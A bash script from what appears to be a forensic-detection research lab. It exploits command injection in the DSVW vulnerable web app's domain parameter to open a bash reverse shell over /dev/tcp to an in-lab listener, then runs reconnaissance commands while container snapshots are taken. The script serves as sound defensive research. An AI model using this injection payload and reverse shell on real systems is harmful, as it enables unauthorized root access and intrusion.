#!/usr/bin/env bash
# S2 — Remote code execution -> reverse shell (reproduces the reference paper's RCE case study, Fig. 6).
#
#   sudo bash scenarios/s2_rce/run.sh [run_id]
#
# DSVW's /?domain= parameter is passed to `subprocess.run("nslookup "+domain, shell=True)`, a classic command
# injection (verified: /?domain=x;id returns uid=0). We inject a reverse shell that connects back to an in-lab
# listener on the node; the listener then drives attacker commands that spawn new processes inside the container,
# which consecutive snapshots capture (the paper's temporal process-tree signal). Everything stays in the VM.
#
# Two reproduction details that matter (documented in the lab notebook):
#  - DSVW runs the injected command under /bin/sh (dash), which has no /dev/tcp, so the reverse shell is wrapped
#    in `bash -c` so bash interprets the /dev/tcp redirection.
#  - High-frequency checkpointing freezes the container ~50% of the time, so a reverse-shell connect() issued
#    during a freeze is refused. The RCE request is therefore retried from here until the listener confirms the
#    shell has connected; once connected (with a command running) it survives subsequent checkpoints.
set -euo pipefail
ROOT="$(cd "$(dirname "$0")/../.." && pwd)"
RUN_ID="${1:-s2-$(date +%Y%m%d-%H%M%S)}"
export KUBECONFIG=${KUBECONFIG:-/etc/kubernetes/admin.conf}
NS=default POD=dsvw CTR=dsvw PORT=4242
GT="python3 $ROOT/scenarios/lib/groundtruth.py"
NODEIP=$(ip -4 addr show cni0 | grep -oE '10\.85\.[0-9]+\.[0-9]+' | head -1)

bash "$ROOT/scenarios/common/reset_dsvw.sh"
IP=$(kubectl get svc dsvw -o jsonpath='{.spec.clusterIP}'); BASE="http://$IP:65412"

$GT init --run "$RUN_ID" --scenario S2 --incident
$GT note --run "$RUN_ID" --key pids.dsvw --value 1
$GT note --run "$RUN_ID" --key attacker_endpoint --value "$NODEIP:$PORT"

WORK=$(mktemp -d); FIFO="$WORK/cmd"; LOG="$WORK/shell.log"; LIS="$WORK/listener.log"; mkfifo "$FIFO"
python3 "$ROOT/scenarios/common/attacker_listener.py" "$FIFO" "$LOG" "$PORT" >"$LIS" 2>&1 &
LISTENER=$!
exec 9>"$FIFO"   # listener opens the FIFO read-side before accept(), so this write-open unblocks at once

sudo rm -rf "$ROOT/artifacts/$RUN_ID"
bash "$ROOT/capture/checkpoint_loop.sh" "$RUN_ID" "$NS" "$POD" "$CTR" 3 48 &
LOOP=$!
sleep 4

$GT event --run "$RUN_ID" --actor system \
  --action "DSVW web application running as PID 1, listening on TCP 65412" \
  --effect "Application available to serve HTTP requests" \
  --indicators "dsvw,65412,python" --min-indicators 1

sleep 2
code_b=$(curl -s -o /dev/null -w '%{http_code}' "$BASE/?id=1")
$GT event --run "$RUN_ID" --actor benign \
  --action "Benign client requested /?id=1 (normal catalogue lookup)" \
  --effect "Application returned a row (HTTP $code_b)" \
  --indicators "id=1" --min-indicators 1

# command injection -> reverse shell, retried until the listener confirms the connection
RAW="x;bash -c \"bash -i >& /dev/tcp/${NODEIP}/${PORT} 0>&1\""
PAYLOAD=$(python3 -c "import urllib.parse,sys; print(urllib.parse.quote(sys.argv[1]))" "$RAW")
for attempt in $(seq 1 15); do
  curl -s -o /dev/null --max-time 40 "$BASE/?domain=$PAYLOAD" &
  sleep 2
  grep -q "reverse shell connected" "$LIS" && break
done
grep -q "reverse shell connected" "$LIS" || { echo "ERROR: reverse shell never connected" >&2; }
$GT event --run "$RUN_ID" --actor attacker \
  --action "Attacker exploited command injection in the domain parameter to spawn a reverse shell (bash) connecting to $NODEIP:$PORT" \
  --effect "A bash process is spawned as a child of the web server and an outbound TCP connection to the attacker is established" \
  --indicators "domain,nslookup,bash,/dev/tcp,reverse shell,$PORT" --min-indicators 2
sleep 3   # let snapshots capture the established reverse shell

$GT event --run "$RUN_ID" --actor attacker \
  --action "Through the reverse shell the attacker ran 'id'" \
  --effect "Confirms command execution as uid 0 (root) inside the container" \
  --indicators "id,uid,root,gid" --min-indicators 2
echo "id" >&9
sleep 3

$GT event --run "$RUN_ID" --actor attacker \
  --action "Through the reverse shell the attacker ran 'uname -a'" \
  --effect "Host/kernel reconnaissance" \
  --indicators "uname,linux,kernel" --min-indicators 1
echo "uname -a" >&9
sleep 3

$GT event --run "$RUN_ID" --actor attacker \
  --action "Through the reverse shell the attacker ran a long recursive filesystem listing ('ls -R -A /')" \
  --effect "A long-running recursive directory listing process appears as a child of the shell across snapshots" \
  --indicators "ls -R,ls,recursive,enumerate,filesystem" --min-indicators 1
# a loop keeps a visible child process alive across several snapshots (the paper's long-lived 'ls -R')
echo "for n in 1 2 3 4 5; do ls -R -A / >/dev/null 2>&1; done" >&9
sleep 9

echo "__CLOSE__" >&9
exec 9>&-
$GT finalize --run "$RUN_ID"
wait $LOOP 2>/dev/null || true
kill $LISTENER 2>/dev/null || true
cp "$LIS" "$LOG" "$ROOT/artifacts/$RUN_ID/" 2>/dev/null || true
rm -rf "$WORK"
echo "S2 complete: run_id=$RUN_ID ($(ls "$ROOT/artifacts/$RUN_ID"/snap*.tar 2>/dev/null | wc -l) snapshots)"
